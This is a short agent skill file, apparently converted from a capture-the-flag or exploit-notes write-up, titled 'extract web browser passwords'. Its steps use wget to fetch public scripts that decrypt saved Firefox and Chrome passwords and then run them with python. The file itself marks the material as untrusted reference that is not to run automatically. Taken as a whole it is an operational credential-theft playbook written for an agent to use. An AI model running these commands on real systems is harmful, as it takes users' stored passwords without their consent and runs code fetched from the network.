---
id: challenge-extract-web-browser-passwords-479123
name: extract web browser passwords
description: Public write-up for extract web browser passwords.
category: pwn
triggers: [extract web browser passwords, general, unknown, extract, web, browser, passwords]
tools: [wget, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-2ea19adca63f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# extract web browser passwords

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-2ea19adca63f.json` (`TECH-444FCAEF1B8CBF4B`)
**Source validation:** `imported`

## When to use

- extract web browser passwords
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
wget https://raw.githubusercontent.com/unode/firefox_decrypt/main/firefox_decrypt.py
python3 firefox_decrypt.py
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
wget https://raw.githubusercontent.com/ohyicong/decrypt-chrome-passwords/main/decrypt_chrome_password.py
python3 decrypt_chrome_password.py
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
